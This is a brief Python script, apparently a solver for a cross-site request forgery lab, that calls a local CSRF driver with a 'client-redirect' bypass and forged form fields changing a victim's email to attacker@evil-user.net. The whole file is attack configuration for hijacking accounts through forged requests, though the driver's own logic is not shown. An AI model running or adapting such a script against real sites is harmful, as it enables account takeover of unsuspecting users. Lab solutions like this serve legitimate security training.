#!/usr/bin/env python3
from lib.csrf import driver


def main() -> None:
    ap = driver.arg_parser()
    ap.set_defaults(bypass="client-redirect", field=["email=attacker@evil-user.net", "submit=1"])
    driver.report(driver.solve(ap.parse_args()))


if __name__ == "__main__":
    main()
